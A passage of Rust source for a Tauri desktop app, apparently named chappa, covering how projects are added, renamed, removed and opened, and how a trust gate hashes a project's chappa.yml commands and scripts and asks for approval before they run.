///. `name: None` (untouched modal field) keeps the
/// return-existing-row behavior untouched.
#[tauri::command]
pub fn add_project(
    projects: State<'_, Projects>,
    path: String,
    name: Option<String>,
) -> Result<ProjectInfoDto, String> {
    let mut inner = projects.store()?;
    let workspace = crate::workspace_file::linked_path(&inner.settings.snapshot().workspace_file);
    let project = add_to_store(
        inner.store.as_mut().unwrap(),
        &path,
        name,
        workspace.as_deref(),
    )?;
    Ok(ProjectInfoDto::from(&project))
}

/// The start of the refusal to add a folder whose `chappa.yml` is the
/// linked workspace file; the window recognises it and offers the rename.
pub const WORKSPACE_FILE_CLASH: &str = "this folder's chappa.yml is the linked workspace file";

/// Why `root` cannot become a project, or `Ok` when it can: it must be a
/// whole path to a folder that exists. A bare name or other relative path
/// would be stored as typed and later resolved against whatever the app's
/// working directory happens to be, so the project would open as
/// "unavailable" with nothing the person could fix but removing it.
fn check_new_project_folder(root: &Path) -> Result<(), String> {
    let shown = root.display();
    if !root.is_absolute() {
        return Err(format!(
            "\"{shown}\" is not a full folder path: choose the folder with Browse…, or type its whole path"
        ));
    }
    if !root.is_dir() {
        return Err(format!(
            "there is no folder at {shown}: create it first, or choose an existing folder with Browse…"
        ));
    }
    Ok(())
}

/// The whole body of `add_project`, minus the `State` — so the name rule is
/// testable against a tempdir store instead of a live Tauri app.
/// `workspace` is the canonical path of the linked workspace file, if any.
pub(crate) fn add_to_store(
    store: &mut ProjectStore,
    path: &str,
    name: Option<String>,
    workspace: Option<&Path>,
) -> Result<project_model::projects::Project, String> {
    let root = Path::new(path);
    check_new_project_folder(root)?;
    // One file is never read under two meanings: a folder whose
    // `chappa.yml` is the workspace file would run its commands twice (once
    // as the workspace's, once as the project's) under two trusts.
    if let Some(ws) = workspace {
        let own = std::fs::canonicalize(root.join(project_model::yml::CHAPPA_YML_NAME))
            .ok()
            .and_then(|p| project_model::workspace_file::LinkedFile::locate(&p).ok())
            .map(|f| f.path);
        if own.as_deref() == Some(ws) {
            return Err(format!(
                "{WORKSPACE_FILE_CLASH} ({}); rename the workspace file to {} (its stacks move to {}) to free chappa.yml for this project",
                ws.display(),
                project_model::workspace_file::WORKSPACE_FILE_NAME,
                project_model::workspace_file::STACK_FILE_NAME,
            ));
        }
    }
    // `chappa.yml` is the project file: a directory that carries one provides
    // the name/icon and becomes the project's store defs.
    let yml = ProjectYml::load(root);
    // The user's EXPLICIT choice (trimmed; blank counts as absent), kept
    // aside: `ProjectStore::add` is idempotent by canonical path and IGNORES
    // the name for an already-registered directory.
    let explicit = name.map(|n| n.trim().to_owned()).filter(|n| !n.is_empty());
    let resolved = match (&yml, explicit.clone()) {
        (Some(yml), _) => resolve_add_name(explicit.clone(), yml, root)?,
        // Bare directory, no project file: the explicit name, else the folder
        // name.
        (None, Some(name)) => name,
        (None, None) => root
            .file_name()
            .map(|s| s.to_string_lossy().into_owned())
            .ok_or_else(|| "cannot derive a project name".to_owned())?,
    };
    let icon = yml.as_ref().and_then(|y| y.icon.clone());
    let project = store
        .add(PathBuf::from(path), resolved, icon)
        .map_err(|e| e.to_string())?;
    if let Some(explicit) = explicit {
        if project.name != explicit {
            // The directory was already registered under another name (a
            // FRESH add takes `explicit` via resolve_add_name, so a mismatch
            // can only mean the existing-row path): the typed name is a
            // rename of the stored row, not noise to drop.
            store.rename(project.id, explicit)?;
            return store
                .get(project.id)
                .cloned()
                .ok_or_else(|| format!("project {} vanished during rename", project.id));
        }
    }
    // A FRESH row (never touched by the native store) adopts the project
    // file's defs; a re-added existing row keeps its stored data untouched.
    if store.get(project.id).is_some_and(|p| p.processes.is_none()) {
        adopt_project_file(store, project.id, yml.as_ref())?;
        return store
            .get(project.id)
            .cloned()
            .ok_or_else(|| format!("project {} vanished during add", project.id));
    }
    Ok(project)
}

/// A freshly added row adopts the project file's defs into the store (empty
/// when the directory has no `chappa.yml`). The file already exists if it is
/// there, so nothing is written; a bare project simply gains no file.
fn adopt_project_file(
    store: &mut ProjectStore,
    id: u32,
    yml: Option<&ProjectYml>,
) -> Result<(), String> {
    let defs = yml.map(|y| y.processes.clone()).unwrap_or_default();
    store.set_processes(id, defs)
}

/// The name rule. An explicit, non-blank-after-trim `name` wins; anything
/// else (`None`, `""`, whitespace) falls back to the old derivation —
/// the yml's `name`, else the directory name — so "defaults to the folder name
/// exactly as today" holds byte for byte.
fn resolve_add_name(
    explicit: Option<String>,
    yml: &ProjectYml,
    root: &Path,
) -> Result<String, String> {
    if let Some(name) = explicit
        .map(|n| n.trim().to_owned())
        .filter(|n| !n.is_empty())
    {
        return Ok(name);
    }
    yml.name
        .clone()
        .or_else(|| root.file_name().map(|s| s.to_string_lossy().into_owned()))
        .ok_or_else(|| "cannot derive a project name".to_owned())
}

/// Rename a project — the switcher's per-row ✎ affordance. The name is
/// written into the project's `chappa.yml` as `name:` (the name the file
/// gives wins at every load, so a rename kept only in projects.json would
/// be undone at the next open), then into the stored row. Live processes
/// are not touched. A blank-after-trim name, an unknown id or a refused
/// write is an `Err` with nothing changed.
#[tauri::command]
pub fn rename_project(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    name: String,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    let wrote = rename_locked(&mut inner, id, &name)
        .map_err(|e| refused_write(&mut inner, &registry, &app, projects.arc(), id, e))?;
    if wrote {
        reload_locked(&mut inner, &registry, &app, projects.arc(), id);
    }
    Ok(())
}

impl Projects {
    /// [`rename_project`] without the reload of an open project's rows
    /// (which needs the window; the file watcher brings it).
    pub fn rename_project(&self, id: u32, name: &str) -> Result<(), String> {
        let mut inner = self.store()?;
        rename_locked(&mut inner, id, name).map(|_| ())
    }
}

/// The rename itself. When the project has a `chappa.yml`, `name:` is set
/// through the guarded write-back, which drafts from the file on disk: a
/// file that does not load, or that changed since its trust was judged,
/// refuses the rename. Trust carries across the write as it does for any
/// edit made in the app. A project without the file only renames its row;
/// a name alone does not create the file. Returns whether the file was
/// written.
fn rename_locked(inner: &mut Inner, id: u32, name: &str) -> Result<bool, String> {
    let name = name.trim();
    if name.is_empty() {
        return Err("project name must not be blank".to_owned());
    }
    let root = inner
        .store
        .as_ref()
        .unwrap()
        .get(id)
        .map(|p| p.path.clone())
        .ok_or_else(|| format!("no such project: {id}"))?;
    let mut wrote = false;
    if root.join(project_model::yml::CHAPPA_YML_NAME).is_file() {
        refuse_while_load_error(inner, id)?;
        let was_trusted = trusted_snapshot(inner, id);
        let base = was_trusted.as_ref().map(|s| s.file_hash.clone());
        let store = inner.store.as_mut().unwrap();
        let on_disk = ProjectYml::load_result(&root).map_err(|e| {
            format!(
                "refusing to write {}: {e}",
                project_model::yml::CHAPPA_YML_NAME
            )
        })?;
        if on_disk.name.as_deref() != Some(name) {
            writeback::apply_on(store, id, base.as_deref(), |_, yml| {
                yml.name = Some(name.to_owned());
                Ok(())
            })?;
            trust_own_write(store, id, was_trusted.as_ref());
            wrote = true;
        }
    }
    inner.store.as_mut().unwrap().rename(id, name.to_owned())?;
    Ok(wrote)
}

/// The stored row follows the name the project file gives (`name:`), so
/// the rail and the switcher show what the file says after an edit made
/// outside the app. A file without a name, or with a blank one, leaves the
/// stored name as it is.
fn follow_file_name(store: &mut ProjectStore, id: u32, name: Option<&str>) {
    let Some(name) = name.map(str::trim).filter(|n| !n.is_empty()) else {
        return;
    };
    if store.get(id).is_some_and(|p| p.name != name) {
        if let Err(e) = store.rename(id, name.to_owned()) {
            log::warn!("project {id}: the name from its project file was not stored: {e}");
        }
    }
}

/// Trust across an edit of the project file that only renamed the project
/// (see [`project_model::yml::differs_only_in_name`]): when the previous
/// version was trusted with these same stacks, gitleaks config and scripts,
/// the renamed one is trusted too. A name runs nothing, and asking again for
/// a file whose every other byte the person already trusted would teach
/// them to click through the prompt. Any other change re-arms the gate.
#[allow(clippy::too_many_arguments)]
fn carry_trust_across_rename(
    store: &mut ProjectStore,
    id: u32,
    previous: Option<&[u8]>,
    now: &[u8],
    new_hash: &str,
    stacks: &[crate::stack_trust::StackSource],
    scan: Option<&ScanConfigSource>,
    scripts: &stack_core::content_trust::ContentSet,
) -> bool {
    let Some(previous) = previous else {
        return false;
    };
    if !project_model::yml::differs_only_in_name(previous, now) {
        return false;
    }
    let previous_hash = crate::stack_trust::project_trust_hash(
        &project_model::yml::trust_file_hash(previous),
        stacks,
        scan,
        scripts,
    );
    if !trusted_content(store, id, &previous_hash) {
        return false;
    }
    store.mark_trusted(id, new_hash.to_owned()).is_ok() && trusted_content(store, id, new_hash)
}

/// Set a project's badge identity (initials + palette colour). A blank or
/// missing half clears that override back to the name-derived default.
#[tauri::command]
pub fn set_project_identity(
    projects: State<'_, Projects>,
    id: u32,
    initials: Option<String>,
    color: Option<String>,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    inner
        .store
        .as_mut()
        .unwrap()
        .set_identity(id, initials, color)
}

/// Forget a project. Never touches the directory; stops any live processes.
#[tauri::command]
pub fn remove_project(
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
) -> Result<(), String> {
    projects.remove_project(&registry, id)
}

impl Projects {
    /// [`remove_project`]: the project's row, its running commands, and
    /// what the app kept for it (its sources' records, the copies of its
    /// trusted files, its run history).
    pub fn remove_project(&self, registry: &Registry, id: u32) -> Result<(), String> {
        let mut inner = self.store()?;
        remove_locked(&mut inner, registry, id)
    }
}

fn remove_locked(inner: &mut Inner, registry: &Registry, id: u32) -> Result<(), String> {
    // Removing a project is the user's own explicit act: what the app kept
    // for its sources goes with it at once (open or not, a saved verdict
    // would block its folder forever otherwise), including the records of
    // sources an untrusted edit had already stopped declaring.
    let mut root = inner
        .store
        .as_ref()
        .unwrap()
        .get(id)
        .map(|p| p.path.clone());
    let mut declared: Vec<(String, ProcessDef)> = inner
        .store
        .as_ref()
        .unwrap()
        .process_defs(id)
        .into_iter()
        .collect();
    if let Some(mut runtime) = inner.runtimes.remove(&id) {
        for (name, proc) in runtime.processes.iter_mut() {
            proc.generation += 1; // cancels any scheduled respawn
            proc.watcher = None;
            proc.watcher_rx = None;
            if let Some(term_id) = proc.term_id.take() {
                registry.close(term_id);
                source_gone(
                    &inner.sources,
                    &runtime.root,
                    name,
                    &proc.def,
                    "was stopped with its project",
                );
            }
            declared.push((name.clone(), proc.def.clone()));
        }
        root = Some(runtime.root.clone());
        inner.notify_changed();
    }
    if let Some(root) = root {
        for name in undeclared_sources(declared.iter().map(|(n, d)| (n.as_str(), d)), |_| false) {
            inner.sources.forget_launched(&root, &name);
        }
        inner.sources.forget_project(&root);
        // The trust decision goes with the row, so the copies of the files
        // it trusted go too.
        crate::stack_trust::forget_kept_text(&root, declared.iter().map(|(n, d)| (n.as_str(), d)));
    }
    // The project's records go with its row; their run history goes with
    // them (the one removal path every record takes).
    let record_ids = inner.store.as_ref().unwrap().record_ids_of(id);
    if let Err(e) = inner.ledger.delete_records(&record_ids) {
        log::warn!("remove project {id}: run history not pruned: {e}");
    }
    inner.store.as_mut().unwrap().remove(id)
}

/// Load a stored project's `chappa.yml` fresh and build per-process runtime
/// state (status `stopped`, nothing spawned). Returns the trust-gate answer:
/// when the current project-file hash isn't recorded as trusted, the frontend
/// must show the auto-start commands and call `confirm_project_trust` before
/// starting them.
#[tauri::command]
pub fn open_project(
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
) -> Result<OpenProjectResult, String> {
    let mut inner = projects.store()?;
    let store = inner.store.as_ref().unwrap();
    let stored = store
        .get(id)
        .cloned()
        .ok_or_else(|| format!("no such project: {id}"))?;
    let root = stored.path.clone();
    // `chappa.yml` is the project file, always — processes come from
    // it, the trust gate guards it, and it is watched for external edits.
    let project_file = root.join(project_model::yml::CHAPPA_YML_NAME);
    let mut trust_prompt: Option<crate::trust_prompt::TrustPrompt> = None;
    let mut scan_pin = ProjectScanConfig::None;
    let mut content_paths: Vec<PathBuf> = Vec::new();
    let mut loaded_bytes = None;
    let unavailable = project_model::native::folder_unavailable(&root);
    let (processes, yml_hash, trust_pending, name, icon) = if unavailable.is_some() {
        // The folder is not there (moved, deleted, a drive not connected):
        // the project keeps its stored commands, shown read-only. Nothing
        // is loaded, trusted, watched or written for it, and every start
        // and edit refuses with the reason until the folder is back.
        (
            store
                .process_defs(id)
                .into_iter()
                .map(|(n, def)| (n, fresh_runtime(&root, def)))
                .collect(),
            String::new(),
            false,
            stored.name.clone(),
            stored.icon.clone(),
        )
    } else if !project_file.exists() {
        // A bare project: no file until the first command is added. Empty
        // defs, no trust gate, no load error — the first mutation
        // materializes chappa.yml, which the armed watcher then reloads.
        (
            IndexMap::new(),
            String::new(),
            false,
            stored.name.clone(),
            stored.icon.clone(),
        )
    } else {
        // Parse and hash ONE read of the file: the hash the trust prompt
        // carries must describe exactly the definitions it lists.
        let (yml, _, bytes) = ProjectYml::load_with_bytes(&root).map_err(|e| {
            format!(
                "cannot load {} in {}: {e}",
                project_model::yml::CHAPPA_YML_NAME,
                root.display()
            )
        })?;
        // A stack runner's definition is part of what is trusted, and so is
        // the project's own gitleaks config.
        let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
        let scan = ScanConfigSource::of(&root, &yml);
        let scripts = crate::stack_trust::command_scripts(&root, &yml.processes);
        content_paths = covered_paths(&root, &scripts, &stacks);
        let yml_hash = crate::stack_trust::project_trust_hash(
            &project_model::yml::trust_file_hash(&bytes),
            &stacks,
            scan.as_ref(),
            &scripts,
        );
        // Trust is read here, while `store`'s borrow of `inner` is still live —
        // below we need `inner` mutably for the runtime swap.
        let trust_pending = !trusted_content(store, id, &yml_hash);
        let mut processes: IndexMap<String, ProcessRuntime> = yml
            .processes
            .into_iter()
            .map(|(n, def)| (n, fresh_runtime(&root, def)))
            .collect();
        if !trust_pending {
            trust_stack_definitions(&mut processes, &stacks);
        }
        scan_pin = next_scan_pin(&ProjectScanConfig::None, scan.as_ref(), !trust_pending);
        pin_scan_config(&mut processes, &scan_pin);
        trust_prompt = project_prompt(
            Some(store),
            id,
            &root,
            &processes,
            &[],
            &stacks,
            &scripts,
            scan.as_ref(),
            yml.broker.as_ref(),
            Some(&bytes),
            false,
        );
        if let Some(s) = &scan {
            if let Some(p) = s.problem() {
                log::warn!(
                    "{}: secretScan.config {} is not used: {p}",
                    root.display(),
                    s.rel
                );
            }
        }
        // chappa.yml is committed: a credential written into it is named
        // (file, command, field; never the value) so it can move to the
        // environment.
        for warning in
            inline_credential_warnings(processes.iter().map(|(n, p)| (n.as_str(), &p.def)))
        {
            log::warn!("{warning}");
        }
        loaded_bytes = Some(bytes);
        let name = yml.name.clone().unwrap_or(stored.name.clone());
        let icon = yml.icon.clone().or(stored.icon.clone());
        (processes, yml_hash, trust_pending, name, icon)
    };
    follow_file_name(inner.store.as_mut().unwrap(), id, Some(&name));

    // Closing any existing runtime makes open_project idempotent: the yml is
    // re-read fresh and previous statuses/watchers are discarded. Live
    // terminals are closed here — the reopen owns the project view, and
    // leaving them running would orphan the process (nothing references it).
    let still_source = |name: &str| processes.get(name).is_some_and(|p| p.def.is_source());
    let declared: Vec<String> = processes
        .iter()
        .filter(|(_, p)| p.def.is_source())
        .map(|(n, _)| n.clone())
        .collect();
    // No file at all is not content anyone trusted.
    let content_trusted = project_file.exists() && !trust_pending;
    if let Some(mut old) = inner.runtimes.remove(&id) {
        for (name, proc) in old.processes.iter_mut() {
            proc.generation += 1;
            proc.watcher = None;
            proc.watcher_rx = None;
            if let Some(term_id) = proc.term_id.take() {
                registry.close(term_id);
                source_gone(
                    &inner.sources,
                    &old.root,
                    name,
                    &proc.def,
                    "was stopped when the project reopened",
                );
            }
        }
        let gone = undeclared_sources(
            old.processes.iter().map(|(n, p)| (n.as_str(), &p.def)),
            still_source,
        );
        settle_undeclared(&inner.sources, &old.root, gone, content_trusted, &declared);
    } else {
        // First open this run: what the file declared when the app last
        // saw it is the working copy in the store.
        let before = inner.store.as_ref().unwrap().process_defs(id);
        let gone = undeclared_sources(before.iter().map(|(n, d)| (n.as_str(), d)), still_source);
        settle_undeclared(&inner.sources, &root, gone, content_trusted, &declared);
    }

    // The file is an import: the store's working copy follows the rows
    // shown (after the settle above, which reads what it held before).
    if project_file.exists() {
        let defs: IndexMap<String, ProcessDef> = processes
            .iter()
            .map(|(n, p)| (n.clone(), p.def.clone()))
            .collect();
        if let Err(e) = project_model::native::note_loaded(inner.store.as_mut().unwrap(), id, &defs)
        {
            log::warn!("open project {id}: working copy not updated: {e}");
        }
    }

    // Watch chappa.yml itself so an external edit (or our own
    // write-back) hot-reloads through the diffing path.
    let watched = unavailable
        .is_none()
        .then(|| yml_watcher_for(&root))
        .flatten();
    let yml_watcher = match (inner.app.clone(), watched) {
        (Some(app), Some((watcher, rx))) => {
            start_yml_reload_consumer(projects.arc(), registry.inner().clone(), app, id, rx);
            Some(watcher)
        }
        _ => None,
    };
    let scan_config_watcher = scan_config_watcher_for(
        inner.app.clone(),
        projects.arc(),
        registry.inner().clone(),
        id,
        None,
        &scan_pin,
    );
    // The previous runtime (a reopen) was dropped above with its watchers.
    let content_watchers = content_watchers_for(
        inner.app.clone(),
        projects.arc(),
        registry.inner().clone(),
        id,
        ContentWatchers::default(),
        &content_paths,
    );

    let trust_hash = yml_hash.clone();
    // Every command is a durable record from the moment it is opened, so
    // the rows carry a record id before their first start.
    let names: Vec<String> = processes.keys().cloned().collect();
    if let Err(e) = inner
        .store
        .as_mut()
        .unwrap()
        .ensure_command_record_ids(id, &names)
    {
        log::warn!("open project {id}: command record ids not assigned: {e}");
    }
    inner.runtimes.insert(
        id,
        ProjectRuntime {
            root: root.clone(),
            yml_hash,
            loaded_bytes,
            processes,
            load_error: unavailable.clone(),
            _yml_watcher: yml_watcher,
            worktrees: None,
            scan_config: scan_pin,
            scan_config_watcher,
            content_watchers,
        },
    );
    // Every process of this project just got a fresh (stopped, no term_id)
    // runtime — including any a `control_start` is currently waiting on.
    inner.notify_changed();
    // An agent may have left a settings file git would commit while the
    // project was closed (here or in a stack worktree): look on open.
    if inner.app.is_some() {
        projects.check_agent_settings(None, root.clone(), Vec::new());
    }
    // The notification fields come off the STORED row (projects.json),
    // never the yml — "chappa.yml is NEVER touched for this".
    let overrides = inner
        .store
        .as_ref()
        .unwrap()
        .get(id)
        .and_then(|p| p.process_overrides.clone());
    Ok(OpenProjectResult {
        project: ProjectInfoDto {
            id,
            name,
            path: root.display().to_string(),
            icon: icon.clone(),
            initials: stored.initials.clone(),
            color: stored.color.clone(),
            notification_level: stored.notification_level.clone(),
            secret_scan: stored.secret_scan,
        },
        trust_pending,
        trust_prompt,
        trust_hash,
        folder_unavailable: unavailable,
        processes: inner
            .runtimes
            .get(&id)
            .unwrap()
            .processes
            .iter()
            .map(|(name, p)| ProjectProcessDto::from_process(name, p, overrides.as_ref()))
            .collect(),
    })
}

/// The trust-gate answer. `run = true` records the yml hash as trusted (the
/// frontend then starts the auto-start processes); `false` just declines —
/// the gate re-arms on the next open.
///
/// `hash` is the `trust_hash` the prompt was built from. Run trusts exactly
/// that content: if the file or the loaded definitions have moved on since
/// the prompt was shown, nothing is trusted and this errs — otherwise
/// whatever landed on disk while the dialog sat open would be trusted (and
/// auto-started) unseen. The reload that the change triggers brings its own
/// prompt.
#[tauri::command]
pub fn confirm_project_trust(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    run: bool,
    hash: Option<String>,
) -> Result<(), String> {
    let shown = hash;
    let mut inner = projects.store()?;
    let root = inner
        .runtimes
        .get(&id)
        .map(|r| r.root.clone())
        .or_else(|| {
            inner
                .store
                .as_ref()
                .unwrap()
                .get(id)
                .map(|p| p.path.clone())
        })
        .ok_or_else(|| format!("no such project: {id}"))?;
    if run {
        // One read of everything the hash covers: the file, the stack
        // definitions, the gitleaks config and the bytes of the files the
        // commands and the stacks run. What is trusted (and kept
        // to explain a later change) is exactly this read.
        let (yml, _, bytes) = ProjectYml::load_with_bytes(&root).map_err(|e| {
            format!(
                "cannot hash {} in {}: {e}",
                project_model::yml::CHAPPA_YML_NAME,
                root.display()
            )
        })?;
        let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
        let scan = ScanConfigSource::of(&root, &yml);
        let scripts = crate::stack_trust::command_scripts(&root, &yml.processes);
        let tail = crate::stack_trust::HashTail::project(&stacks, scan.as_ref(), &scripts);
        let hash = tail.hash(&project_model::yml::trust_file_hash(&bytes));
        let loaded = inner.runtimes.get(&id).map(|r| r.yml_hash.as_str());
        trust_answer_matches(shown.as_deref(), loaded, &hash)?;
        if let Some(why) = crate::stack_trust::content_refusal(&stacks, &scripts) {
            return Err(why);
        }
        // The person's key approves exactly this content before it is
        // trusted; the signed grant is what later reads of the trust check.
        let name = inner
            .store
            .as_ref()
            .and_then(|s| s.get(id))
            .map(|p| p.name.clone())
            .unwrap_or_else(|| root.display().to_string());
        crate::touch_gate::require(&crate::touch_gate::Action {
            kind: person_gate::grant::ActionKind::TrustProject,
            target: &crate::touch_gate::project_target(&root),
            content_hash: &hash,
            description: &format!(
                "Trust what {name}'s {} runs (its commands, stacks and scan config)",
                project_model::yml::CHAPPA_YML_NAME
            ),
        })?;
        mark_trusted_with_config(inner.store.as_mut().unwrap(), id, &root, hash.clone())?;
        // The files the environments' commands name, as just trusted: a
        // hook runs only while they are still these.
        crate::project_environments::keep_trusted_scripts(
            inner.store.as_mut().unwrap(),
            id,
            &root,
            &yml,
        );
        crate::stack_trust::keep_trusted_content(
            &root,
            crate::stack_trust::SCRIPTS_RECORD,
            &scripts,
            &stacks,
        );
        crate::trust_prompt::keep(
            &root,
            crate::trust_prompt::PROJECT_RECORD,
            &crate::trust_prompt::content_of(&yml.processes, &stacks, &scripts),
        );
        crate::trust_prompt::keep_text(
            &root,
            crate::trust_prompt::PROJECT_TEXT_RECORD,
            &bytes,
            &tail,
        );
        // The sources this content stopped declaring may let go of their
        // kept records now; read the declared ones from exactly what was
        // trusted.
        let declared: Vec<String> = yml
            .processes
            .iter()
            .filter(|(_, d)| d.is_source())
            .map(|(n, _)| n.clone())
            .collect();
        inner.sources.content_trusted(&root, &declared);
        // The stack runners start again under what was just trusted
        // (their definition, or the project's gitleaks config).
        let app_handle = inner.app.clone();
        let relaunch = match inner.runtimes.get_mut(&id) {
            Some(r) => {
                let mut names = trust_stack_definitions(&mut r.processes, &stacks);
                r.scan_config = next_scan_pin(&r.scan_config, scan.as_ref(), true);
                for n in pin_scan_config(&mut r.processes, &r.scan_config) {
                    if !names.contains(&n) {
                        names.push(n);
                    }
                }
                r.scan_config_watcher = scan_config_watcher_for(
                    app_handle,
                    projects.arc(),
                    registry.inner().clone(),
                    id,
                    r.scan_config_watcher.take(),
                    &r.scan_config,
                );
                names
            }
            None => Vec::new(),
        };
        relaunch_locked(&mut inner, &registry, &app, projects.arc(), id, &relaunch);
        Ok(())
    } else {
        Ok(())
    }
}

/// Whether a Run answer may trust `on_disk`: it must be the content the
/// prompt showed (`shown`, when the caller sent it) and the content the open
/// runtime has loaded (`loaded`, when the project is open), since those are
/// the definitions the frontend is about to auto-start.
fn trust_answer_matches(
    shown: Option<&str>,
    loaded: Option<&str>,
    on_disk: &str,
) -> Result<(), String> {
    let stale = shown.is_some_and(|h| h != on_disk) || loaded.is_some_and(|h| h != on_disk);
    if stale {
        return Err(format!(
            "{} changed after the prompt was shown; nothing was trusted",
            project_model::yml::CHAPPA_YML_NAME
        ));
    }
    Ok(())
}

/// The trust prompt for an open project's loaded content, asked again when
/// a start was refused because that content is not trusted (the person
/// skipped the prompt, or an edit is waiting for an answer). It lists every
/// command, not only the auto-start ones: the one being started may be any
/// of them. `hash` is what `confirm_project_trust` must be answered with.
#[derive(Debug, Clone, Serialize)]
pub struct TrustPromptDto {
    pub hash: String,
    pub prompt: crate::trust_prompt::TrustPrompt,
}

#[tauri::command]
pub fn project_trust_prompt(
    projects: State<'_, Projects>,
    id: u32,
) -> Result<TrustPromptDto, String> {
    let inner = projects.store()?;
    let runtime = inner
        .runtimes
        .get(&id)
        .ok_or_else(|| format!("project {id} is not open"))?;
    let defs: IndexMap<String, ProcessDef> = runtime
        .processes
        .iter()
        .map(|(n, p)| (n.clone(), p.def.clone()))
        .collect();
    let stacks = crate::stack_trust::stack_sources(&runtime.root, &defs);
    let scripts = crate::stack_trust::command_scripts(&runtime.root, &defs);
    let yml = ProjectYml::load_result(&runtime.root).ok();
    let scan = yml
        .as_ref()
        .and_then(|yml| ScanConfigSource::of(&runtime.root, yml));
    let broker = yml.and_then(|yml| yml.broker);
    let prompt = project_prompt(
        inner.store.as_ref(),
        id,
        &runtime.root,
        &runtime.processes,
        &[],
        &stacks,
        &scripts,
        scan.as_ref(),
        broker.as_ref(),
        runtime.loaded_bytes.as_deref(),
        true,
    )
    .expect("built when asked to always");
    Ok(TrustPromptDto {
        hash: runtime.yml_hash.clone(),
        prompt,
    })
}

/// The trust prompt for a project's loaded content (`processes`, with the
/// ones in `held_back` stopped by the change and waiting to start again),
/// `None` when nothing in it would run without a click (see
/// [`crate::trust_prompt::asks`]); with `always` it is built regardless (a
/// start refused for want of trust asks about the whole file). What was
/// trusted last comes from the record kept beside the project's trust;
/// `bytes` are the file exactly as the loaded hash was computed from them,
/// diffed against the text kept when it was trusted.
#[allow(clippy::too_many_arguments)]
fn project_prompt(
    store: Option<&ProjectStore>,
    id: u32,
    root: &Path,
    processes: &IndexMap<String, ProcessRuntime>,
    held_back: &[String],
    stacks: &[crate::stack_trust::StackSource],
    scripts: &stack_core::content_trust::ContentSet,
    scan: Option<&ScanConfigSource>,
    broker: Option<&stack_core::yaml::Value>,
    bytes: Option<&[u8]>,
    always: bool,
) -> Option<crate::trust_prompt::TrustPrompt> {
    use crate::trust_prompt as tp;
    let defs: IndexMap<String, ProcessDef> = processes
        .iter()
        .map(|(n, p)| (n.clone(), p.def.clone()))
        .collect();
    // The credential broker's baseline is part of the file: whoever trusts
    // it lets agents reach those services, so it is shown, and asks.
    // The environments' commands are part of the file too: a section that
    // names any is shown, and asks.
    let environment_lines = bytes
        .map(crate::project_environments::trust_lines_of)
        .unwrap_or_default();
    if !always
        && broker.is_none()
        && environment_lines.is_empty()
        && !tp::asks(&defs, held_back, stacks, scripts, scan.is_some())
    {
        return None;
    }
    let stored = store.and_then(|s| s.get(id));
    let mut notes: Vec<tp::PromptNote> = scan
        .map(|s| s.prompt_entry(stored.and_then(|p| p.trusted_scan_config.as_deref())))
        .into_iter()
        .collect();
    notes.extend(
        broker
            .map(broker::policy::trust_lines)
            .unwrap_or_default()
            .into_iter()
            .map(|text| tp::PromptNote {
                warn: false,
                text,
                file: None,
            }),
    );
    notes.extend(environment_lines.into_iter().map(|text| tp::PromptNote {
        warn: false,
        text,
        file: None,
    }));
    let previous = tp::Previous::of(
        stored.is_some_and(|p| p.trusted_hash.is_some()),
        tp::kept(root, tp::PROJECT_RECORD),
    );
    // The kept text is the baseline only for the hash the trust record
    // holds and the person's grant covers.
    let trusted = stored.and_then(|p| p.trusted_hash.as_deref()).filter(|h| {
        crate::touch_gate::granted(
            person_gate::grant::ActionKind::TrustProject,
            &crate::touch_gate::project_target(root),
            h,
        )
    });
    let kept_text = tp::kept_text(root, tp::PROJECT_TEXT_RECORD);
    let file_text = tp::text_change(
        project_model::yml::CHAPPA_YML_NAME,
        bytes,
        kept_text.as_ref(),
        trusted,
    );
    Some(tp::file_prompt(tp::FileInputs {
        kind: tp::PromptKind::Project,
        root,
        commands: tp::listed(&defs, held_back),
        stacks,
        scripts,
        scripts_record: crate::stack_trust::SCRIPTS_RECORD,
        notes,
        previous,
        file_text,
    }))
}

/// Current process statuses for the loaded project (reconcile / refresh).
#[tauri::command]
pub fn list_project_processes(
    projects: State<'_, Projects>,
    id: u32,
) -> Result<Vec<ProjectProcessDto>, String> {
    let inner = projects.store()?;
    let runtime = inner
        .runtimes
        .get(&id)
        .ok_or_else(|| format!("project {id} is not open"))?;
    // RAW per-process overrides straight off the stored row. A
    // project that is open but no longer stored (removed mid-session) simply
    // has no overrides.
    let overrides = inner
        .store
        .as_ref()
        .unwrap()
        .get(id)
        .and_then(|p| p.process_overrides.as_ref());
    Ok(runtime
        .processes
        .iter()
        .map(|(name, p)| ProjectProcessDto::from_process(name, p, overrides))
        .collect())
}

/// Persistence: set or clear a notification level.
///
/// `process_name = None` targets the PROJECT default; `Some(name)` targets
/// that process's override. `level = None` CLEARS (removes the override /
/// resets the project field to `None` = 'all'). A `level` outside
/// `"all" | "important" | "none"` is an error and persists nothing.
///
/// Deliberately store-only: the pump keeps emitting raw events and filtering
/// happens at the UI decision function, so levels change with zero Rust
/// churn. Nothing here reaches into the registry.
#[tauri::command]
pub fn set_notification_level(
    projects: State<'_, Projects>,
    project_id: u32,
    process_name: Option<String>,
    level: Option<String>,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    inner
        .store
        .as_mut()
        .unwrap()
        .set_notification_level(project_id, process_name.as_deref(), level)
}

// ---- chappa.yml write-back + chappa-side per-process toggles ------
//
// Every yml mutation goes through `project_model::writeback::apply` (fresh load
// → edit → one-time backup → concurrent-change re-hash → atomic write; a
// mid-flight external write refuses with `writeback::CHANGED_ON_DISK` and
// `refused_write` reloads immediately), then `after_own_write`: the
// trust hash follows the file when it was trusted before (the user made
// this edit), and the project reloads through the SAME diffing path the
// the chappa.yml watcher uses — so a mutation that only touches process B never
// restarts process A, and our own write echoing back through the watcher
// 500ms later is a no-op diff.

/// The editor's form (wire: camelCase). `working_dir` empty/blank = project
/// root; `env` keeps the row order the user typed (IndexMap end to end).
#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProcessDefDto {
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub working_dir: Option<String>,
